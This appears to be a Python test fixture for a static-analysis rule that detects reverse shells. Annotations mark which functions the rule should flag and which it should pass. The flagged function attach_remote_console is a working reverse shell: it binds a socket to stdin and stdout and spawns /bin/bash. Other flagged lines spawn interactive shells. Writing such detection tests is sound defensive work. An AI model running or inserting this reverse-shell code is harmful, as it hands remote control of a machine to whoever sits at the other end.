import os
import pty
import socket
import subprocess


def attach_remote_console(peer, port):
    link = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    link.connect((peer, port))
    # ruleid: vygl.python.reverse-shell.socket-fd-shell
    os.dup2(link.fileno(), 0)
    # ruleid: vygl.python.reverse-shell.socket-fd-shell
    os.dup2(link.fileno(), 1)
    # ruleid: vygl.python.reverse-shell.socket-fd-shell
    pty.spawn("/bin/bash")


def drop_to_shell():
    # ruleid: vygl.python.reverse-shell.socket-fd-shell
    subprocess.call(["/bin/sh", "-i"])
    # ruleid: vygl.python.reverse-shell.socket-fd-shell
    pty.spawn(["/bin/sh", "--noprofile"])


def redirect_output_to_logfile(log_path):
    journal = open(log_path, "ab", buffering=0)
    # ok: vygl.python.reverse-shell.socket-fd-shell
    os.dup2(journal.fileno(), 1)
    # ok: vygl.python.reverse-shell.socket-fd-shell
    os.dup2(journal.fileno(), 2)


def record_terminal_session(transcript):
    # ok: vygl.python.reverse-shell.socket-fd-shell
    pty.spawn(["/usr/bin/script", "-q", transcript])


def list_mounts():
    # ok: vygl.python.reverse-shell.socket-fd-shell
    return subprocess.call(["/bin/sh", "-c", "mount | sort"])
